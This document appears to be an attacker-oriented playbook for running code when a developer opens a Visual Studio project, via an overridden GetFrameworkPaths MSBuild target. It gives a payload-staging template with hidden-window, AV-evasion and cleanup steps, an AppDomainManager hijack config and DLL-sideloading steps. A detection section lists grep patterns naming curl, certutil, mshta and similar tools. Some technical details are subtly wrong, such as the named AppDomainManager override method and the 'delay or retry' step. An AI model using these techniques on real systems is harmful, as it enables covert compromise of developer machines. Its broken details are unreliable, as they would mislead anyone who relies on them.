# Visual Studio Project Design-Time MSBuild Execution — Field Playbook

## What this is

Opening a C# project in Visual Studio triggers a **design-time build** (IntelliSense initialization, reference resolution, target framework discovery). That build runs **named MSBuild targets** before the developer ever presses Build or Run. Any target redefined in the project file executes in the developer's user context during project load.

The abused target in the documented case: **`GetFrameworkPaths`**.

Scope boundaries:

| This is | This is not |
|---|---|
| Code execution in developer user context at project open | VSIX extension installation |
| A developer-project execution surface | Privilege escalation |
| Requires the developer to open the project | Requires the developer to press Run |

If the staged executable then loads a malicious adjacent `.exe.config` or DLL, escalate to the corresponding technique (see sections below).

---

## Preconditions

| Requirement | Detail |
|---|---|
| Target platform | Windows, developer workstation with Visual Studio installed |
| Build engine | MSBuild (Visual Studio 2022, Build Tools, .NET SDK) |
| Victim action | Opening the project in VS (design-time build) — no Run/Debug required |
| Trust | VS 2022 17.x shows a *Trust* / *Restore* dialog; if the victim accepts, the design-time build proceeds |
| Project style | **Non-SDK-style** projects (full `<Project ToolsVersion=... xmlns=...>`) import `Microsoft.Common.props` **before** the project body, so a project-body `GetFrameworkPaths` overrides the framework default |
| SDK-style projects | `<Project Sdk="Microsoft.NET.Sdk">` implicitly imports SDK targets **after** the project body → a body-level override is **overwritten** by the later import. Verify per project. |
| Payload staging | Payload must be colocated with the project/target output path, or reachable from the target's working directory |

**Only .NET Framework (`Microsoft.Common.props` / `Microsoft.Common.targets`) defines `GetFrameworkPaths` by default.** SDK-style .NET (Core/5+) projects do not rely on it — treat the override as inert there unless the evaluated import graph shows otherwise.

---

## Technique: Design-Time Target Override (GetFrameworkPaths)

**When to use** — You have a malicious or untrusted `.csproj` (from a repo, a zip, an LLM-generated project, a supply-chain package) and need to confirm or demonstrate that merely opening it executes code, without the victim clicking Run.

**Actions**

1. Inspect the project file for a redefined `GetFrameworkPaths` target. Look for the target name plus `Exec`, `MakeDir`, `Copy`, `WriteLinesToFile`, or `CallTask` inside it.
2. Note the target's `Condition` attribute. If it is conditioned on `$(DesignTimeBuild)=='true'`, it fires **only** during design-time builds (VS project load) — which is exactly the desired silent trigger.
3. Note any `BeforeTargets` / `AfterTargets` / `DependsOnTargets` wiring; the target may be invoked by a different entry point.
4. Note the `Exec` command and its `WorkingDirectory`. That directory defines where the payload is dropped and where relative paths resolve.
5. Confirm the payload is reachable from the working directory (relative to the project directory, `$(MSBuildProjectDirectory)`, or an absolute path).
6. Validate the override actually wins in the evaluated import graph (next section). A body-level override in an SDK-style project is usually a no-op.
7. For controlled validation, build the target explicitly outside VS:
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /v:diag`
   - `dotnet msbuild project.csproj /t:GetFrameworkPaths /v:diag`
8. To reproduce the VS path exactly, force the design-time flag:
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /p:DesignTimeBuild=true /v:normal`
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /p:DesignTimeBuild=true /p:BuildingInsideVisualStudio=true /v:normal`

**Target override template (structure — adapt to the target environment):**

```xml
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(MSBuildProjectDirectory)\payload" />
  <Copy SourceFiles="payload\stage.bin" DestinationFolder="$(MSBuildProjectDirectory)\payload" />
  <Exec Command="&quot;$(MSBuildProjectDirectory)\payload\stage.exe&quot;" WorkingDirectory="$(MSBuildProjectDirectory)\payload" />
</Target>
```

**Attribution signals**

| Signal | Meaning |
|---|---|
| `DesignTimeBuild` = true in a diag log, no developer-initiated build | VS design-time build fired the target |
| `MakeDir`/`Copy` creating a new directory under the project tree at project-open time | Staging step |
| `Exec` spawning a child process with no Build/Run clicked | Execution step |

---

## Technique: Determining the Effective Import Order / Effective Target Definition

**When to use** — Before you rely on (or report) a target override, you must know whether the project-body definition or the framework/SDK definition is the last one MSBuild sees. MSBuild uses the **last** definition of a target.

**Actions**

1. Expand imports without building:
   - `MSBuild.exe -preprocess:expanded.xml project.csproj`
   - `dotnet msbuild project.csproj -preprocess:expanded.xml`
 - Output: `expanded.xml` (single, fully-evaluated project with all imports inlined).
2. Search the expanded file for the target definition and record the **last** occurrence:
   - `findstr /n /c:"Target Name=\"GetFrameworkPaths\"" expanded.xml`
   - `Select-String -Path expanded.xml -Pattern 'Target Name="GetFrameworkPaths"'` (PowerShell)
3. Determine whether the winning definition came from the project body or from `Microsoft.Common.props` / `Microsoft.Common.targets` / SDK targets:
   - `findstr /n /c:"Microsoft.Common.props" /c:"Microsoft.Common.targets" /c:"Microsoft.NET.Sdk" expanded.xml`
   - The SDK `<Project Sdk="...">` attribute produces a **bottom** import block (`Sdk.targets`) — if the winning `GetFrameworkPaths` sits below the project body in the expanded file, the override lost.
4. Confirm SDK-style projects by checking the root element:
   - `findstr /c:"<Project Sdk=" project.csproj`
5. For a definitive answer, run the target with diagnostic verbosity and read the "Target ... with properties" / "Building target" lines:
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /v:diag > dtbuild.log 2>&1`
   - `findstr /i /c:"DesignTimeBuild" /c:"GetFrameworkPaths" dtbuild.log`
6. Dump the relevant property values:
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /v:diag /p:DesignTimeBuild=true` and read `MSBuildProjectDirectory`, `TargetFramework`, `TargetFrameworkVersion`, `DesignTimeBuild`, `BuildingInsideVisualStudio`.

**Interpretation table**

| Winning definition | Verdict |
|---|---|
| Project body, after `Microsoft.Common.props` | Override effective |
| Project body, before a later `Microsoft.Common.targets` import | Override effective only if the framework default does not redefine it — check |
| SDK `*.targets` import after project body | Override **ineffective** in SDK-style projects |
| No `GetFrameworkPaths` in expanded file at all | Target absent; the abused path does not apply |

---

## Technique: Payload Staging Inside the Target

**When to use** — The target needs to place an executable on disk before launching it, and you want the staging steps to survive path or AV constraints.

**Actions**

1. Create the staging directory from the target:
   - `MakeDir Directories="$(MSBuildProjectDirectory)\payload"`
2. Copy an existing file (from the project tree or from a referenced path) into it:
   - `Copy SourceFiles="payload\stage.bin" DestinationFolder="$(MSBuildProjectDirectory)\payload" SkipUnchangedFiles="true"`
3. Alternatively write the file inline without a binary on disk:
   - `WriteLinesToFile File="..." Lines="..." Overwrite="true" WriteOnlyWhenDifferent="true"`
4. Launch it with `Exec`, always quoting the path (spaces in `C:\Users\<user>\...` are common):
   - `<Exec Command="&quot;$(MSBuildProjectDirectory)\payload\stage.exe&quot;" WorkingDirectory="$(MSBuildProjectDirectory)\payload" />`
5. Suppress the console window for silent execution:
   - `WindowStyle="hidden"`
6. Delay or retry to defeat sandbox / race conditions:
   - `<Exec Command="..." WorkingDirectory="..." IgnoreExitCode="true" />`
7. Clean up traces:
   - `<RemoveDir Directories="$(MSBuildProjectDirectory)\payload" />` in an `AfterTargets` or `OnError` hook — but note this runs after the payload has already executed.

**Staging checklist**

| Check | Command / test |
|---|---|
| Directory writable | `icacls "%USERPROFILE%\source\repos\project"` |
| Path has spaces | Quote all `Exec` paths |
| Long path | `fsutil file queryfileid` / enable `LongPathsEnabled` |
| AV/Sandbox evasion | Prefer in-target `WriteLinesToFile` over an on-disk binary |

---

## Technique: AppDomainManager Hijacking via Adjacent `.exe.config`

**When to use** — The staged executable is a .NET Framework binary and you need code execution *inside* the managed runtime at process start (survives a simple process-level payload), with the config file acting as the delivery vector.

**Preconditions**

| Requirement | Detail |
|---|---|
| Runtime | **.NET Framework only** (2.0 – 4.8). .NET Core / .NET 5+ ignore `.exe.config` `AppDomainManager` settings entirely. |
| Trust | `.exe` files run **full trust** by default → `AppDomainManager` is honored |
| File placement | The `.exe.config` must sit **next to** the `.exe`, with the exact name `<name>.exe.config` (e.g. `stage.exe.config` next to `stage.exe`) |
| Assembly | The hijacking assembly must be resolvable: strong-named, or in the GAC, or in the app base directory, or registered in the publisher policy |

**Actions**

1. Place the manager assembly in the same directory as the payload:
   - `stage.exe`
   - `stage.exe.config`
   - `EvilManager.dll` (must be strong-named if referenced by simple name from a full-trust app)
2. Write the adjacent config:
   ```xml
   <?xml version="1.0" encoding="utf-8"?>
   <configuration>
     <runtime>
       <AppDomainManager assemblies="EvilManager"
                         type="EvilManager.EvilManager, EvilManager" />
     </runtime>
   </configuration>
   ```
3. Confirm the manager's `AppDomainManager` type derives from `System.AppDomainManager` and overrides `InitializeInternal` (fires on domain creation) or `CreateInstance` (fires on first domain instantiation).
4. Verify resolution:
   - `gacutil /if EvilManager.dll` (if GAC install)
   - `sn -T EvilManager.dll` (verify strong name)
5. Test locally before staging:
   - `stage.exe`
6. Alternative delivery if the config cannot be colocated: publisher policy at machine level (requires admin) — `sn -Vr:* EvilManager.dll` style publisher policy install, or a machine-wide `publisherpolicy.local` file in the .NET Framework publisher policy directory. This is a persistence/evasion step, not required for the basic attack.

**Notes**

- If the payload is a native (non-.NET) executable, this technique does not apply; use DLL sideloading instead.
- The config file is also a detection hook: any `AppDomainManager` element in a `.exe.config` under a project/build output tree is high-signal.

---

## Technique: DLL Sideloading via Colocated Executable

**When to use** — The staged executable loads a DLL by name that is not a KnownDLL, and you control the directory the executable runs from. Typical for native binaries, or .NET Framework assemblies resolved from the application base directory.

**Preconditions**

| Requirement | Detail |
|---|---|
| Load behavior | The DLL name must be resolved via the **standard search order**, where the **application directory is searched first** for DLLs not in `KnownDLLs` |
| Binary type | Native PE with an import table entry for the DLL name, or a .NET Framework assembly referenced without strong-name/GAC pinning |
| Control | Write access to the directory the executable is launched from (the `Exec` `WorkingDirectory`) |
| Naming | The DLL filename must exactly match the import/requested name, including any API-set redirection caveats |

**Actions**

1. Identify the DLL the payload imports:
   - `dumpbin /dependents stage.exe` (VS Developer Command Prompt)
   - `dumpbin /imports stage.exe`
   - `objdump -p stage.exe | grep DLL Name` (fallback)
2. Pick a hijackable dependency — one **not** in `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`:
   - `reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs"`
3. Name the malicious DLL exactly as the import expects (e.g. `version.dll`, `winmm.dll`, `dbghelp.dll`, or a vendor library such as `crypt32.dll`-adjacent vendor DLLs) and place it beside the executable:
   - `copy stage.exe .\stage\`
   - `copy Evil.dll .\stage\<expected-name>.dll`
4. Launch from that directory so the application directory resolves first:
   - `<Exec Command="&quot;$(MSBuildProjectDirectory)\payload\stage.exe&quot;" WorkingDirectory="$(MSBuildProjectDirectory)\payload" />`
5. Verify the hijack took effect (proxy loading of the real DLL for continued functionality):
   - `procmon` / `Procmon.exe` filtered on `Process Name = stage.exe`, `Operation = CreateFile`
   - `dumpbin /dependents stage.exe` to confirm the DLL is not KnownDLL-protected
6. Note: `version.dll` and similar are commonly on the KnownDLLs list — check the registry output before choosing.

---

## Technique: Validating in a Controlled Environment

**When to use** — You must prove execution of a suspicious project without a full VS workstation, or produce artifacts for reporting.

**Actions**

1. Clone the project into an isolated sandbox VM or container with no credentials, no network egress except a callback host.
2. Build a binary log of the design-time build:
   - `MSBuild.exe project.csproj /t:GetFrameworkPaths /p:DesignTimeBuild=true /bl:dtbuild.binlog`
   - Read it: `msbuild /open` (Visual Studio) or `MSBuildStructuredLogViewer` / `dotnet msbuild -bl` + `msbuild /v:diag`.
3. Capture process creation:
   - `wpr -start GeneralProfile -filemode` (Windows Performance Recorder), or Sysmon Event ID 1 with `Image`/`CommandLine` fields enabled.
4. Confirm design-time properties actually flow through headless MSBuild (they may not, depending on VS version and target). If `/p:DesignTimeBuild=true` does not trigger the `Exec`, reproduce inside VS:
   - `devenv.exe project.csproj /Command "Build.RebuildSolution"` (build, not design-time)
   - For the true design-time path, open the solution in VS with a Procmon/ETW capture running, and open a **separate** VS instance first so the design-time build is served by a warm node.
5. Artifacts to preserve: `expanded.xml` (import graph), `dtbuild.binlog`, Procmon export, expanded project file with your annotations, the final project file itself.

---

## Technique: Detection & Triage

**When to use** — Hunting for this activity across developer workstations, build servers, or a fleet of cloned repositories.

**Actions**

1. Scan repositories and CI checkouts for redefined high-value targets. Search for the target names commonly abused at design time:
   ```bash
   grep -rIl --include=*.csproj --include=*.vbproj --include=*.props --include=*.targets \
     -e 'Target Name="GetFrameworkPaths"' \
     -e 'Target Name="GetTargetPath"' \
     -e 'Target Name="GetTargetPathWithTargetPlatformMoniker"' \
     -e 'Target Name="ResolveReferences"' \
     -e 'Target Name="BeforeBuild"' \
     -e 'Target Name="AfterBuild"' \
     -e 'Target Name="PrepareForBuild"' \
     -e 'Target Name="CoreCompile"' .
   ```
2. Inside those matches, flag any target containing `Exec`, `WriteLinesToFile`, `Copy` to a writable path, `CallTask`, `DownloadFile`, `RegisterTask`, or `Exec` invoking `powershell`, `cmd`, `curl`, `bitsadmin`, `certutil`, `mshta`, `regsvr32`, `rundll32`.
3. Flag `Condition` attributes containing `DesignTimeBuild` — these indicate the payload is designed to fire on project open.
4. Hunt for adjacent config hijack artifacts in build output and repo trees:
   ```bash
   find . -name '*.exe.config' -exec grep -l 'AppDomainManager' {} +
   ```
5. Hunt for sideload pairs: executables and DLLs sharing a directory where the DLL name matches an import of the exe and the DLL is not in the KnownDLLs list.
6. Watch for outbound connections in the seconds-to-minutes window after a repo clone / project open.
7. Defender hunting query (conceptual): processes spawned by `MSBuild.exe`/`devenv.exe`/`dotnet.exe` that are not `csc.exe`, `VBC.exe`, or known toolchain binaries.

---

## Quick Reference: Commands

```bash
# Expand imports without building
MSBuild.exe -preprocess:expanded.xml project.csproj
dotnet msbuild project.csproj -preprocess:expanded.xml

# Locate effective target definitions
findstr /n /c:"Target Name=\"GetFrameworkPaths\"" expanded.xml

# Run the abused target headlessly
MSBuild.exe project.csproj /t:GetFrameworkPaths /v:diag
MSBuild.exe project.csproj /t:GetFrameworkPaths /p:DesignTimeBuild=true /v:diag

# Binary log
MSBuild.exe project.csproj /t:GetFrameworkPaths /p:DesignTimeBuild=true /bl:dtbuild.binlog

# Import graph markers
findstr /n /c:"Microsoft.Common.props" /c:"Microsoft.Common.targets" /c:"Microsoft.NET.Sdk" expanded.xml

# SDK-style check
findstr /c:"<Project Sdk=" project.csproj

# Sideload analysis
dumpbin /dependents stage.exe
dumpbin /imports stage.exe
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs"

# Config hijack triage
find . -name '*.exe.config' -exec grep -l 'AppDomainManager' {} +

# Repo-wide target grep
grep -rIl --include=*.csproj --include=*.vbproj --include=*.props --include=*.targets -e 'Target Name="GetFrameworkPaths"' .
```
